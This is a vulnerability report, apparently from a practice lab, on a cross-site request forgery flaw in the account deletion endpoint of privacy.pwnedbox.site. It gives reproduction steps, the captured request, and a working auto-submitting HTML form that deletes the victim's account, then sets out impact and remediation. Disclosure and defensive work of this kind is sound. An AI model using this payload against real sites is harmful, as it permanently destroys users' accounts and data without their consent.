## Title
CSRF Account Wipe - Irreversible Data Deletion

## Description
**Affected URL:** https://privacy.pwnedbox.site/

The account deletion functionality is vulnerable to Cross-Site Request Forgery (CSRF). The application does not adequately verify whether the authenticated user intentionally initiated the deletion request.

An attacker can create an HTML page that automatically submits a POST request to `/index.php?action=delete` through the victim's authenticated browser session. This allows the attacker to trigger permanent account deletion without the victim's explicit consent.

## Steps to Reproduce
1. Log in to the victim account and navigate to My Account.
2. Capture the account deletion request using Burp Suite.
3. Generate a CSRF PoC for `/index.php?action=delete`.
4. Open the generated HTML page in the victim's authenticated browser.
5. Verify that the victim's account and associated data are deleted.

## POC (Proof of Concept)
**Lab Address:** https://privacy.pwnedbox.site/

**Affected Endpoint:** `/index.php?action=delete`

**HTTP Method:** POST

**Captured Request:**
```http
POST /index.php?action=delete HTTP/1.1
Host: privacy.pwnedbox.site
Cookie: PHPSESSID=<victim-session>
Content-Length: 0
```

**CSRF PoC HTML:**
```html
<html>
<body>
<form action="https://privacy.pwnedbox.site/index.php?action=delete"
      method="POST">
    <input type="submit" value="Submit request">
</form>
<script>
    history.pushState('', '', '/');
    document.forms[0].submit();
</script>
</body>
</html>
```

**Observed Result:**
- The CSRF page automatically submitted the account deletion request.
- The victim's authenticated session processed the request.
- The application redirected to the sign-in page.
- A confirmation message displayed: **"Your account and all associated data have been permanently deleted."**

**Screenshot Evidence:**
1. Victim and attacker sessions showing their account details and order history.
<img width="1919" height="973" alt="image" src="https://github.com/user-attachments/assets/d046c3a8-acba-4221-a072-31b894cf607e" />

2. Burp Suite showing the POST request to `/index.php?action=delete`.
<img width="1919" height="1013" alt="image" src="https://github.com/user-attachments/assets/ac5445a3-36be-4ff4-9780-e896c980a9b8" />

3. Burp Suite CSRF PoC generator displaying the automatically submitted form.
<img width="785" height="786" alt="image" src="https://github.com/user-attachments/assets/5911df60-fe92-421a-80b7-8e88a067c5e1" />

4. Generated CSRF HTML page opened in the browser.
<img width="1918" height="956" alt="image" src="https://github.com/user-attachments/assets/3da60b7d-f019-4a9a-88d6-b0655eb4d83a" />

5. Application displaying the successful permanent account deletion message.
<img width="1919" height="997" alt="image" src="https://github.com/user-attachments/assets/5852b838-27dc-4586-89ad-2bfbcfb31d7f" />



## Impact
An attacker can remotely trigger permanent deletion of a victim's account without their knowledge or consent.

- Unauthorized account deletion.
- Permanent loss of account information and associated data.
- Loss of order history and saved account information.
- Potential disruption of access to services associated with the account.

## Remediation
1. Implement anti-CSRF tokens and validate them on all account deletion requests.
2. Require password re-authentication before permanently deleting an account.
3. Add an explicit confirmation step for destructive actions.
4. Validate the `Origin` and `Referer` headers as additional CSRF protection.
5. Configure session cookies with the `SameSite` attribute.
6. Notify users when an account deletion request is processed.
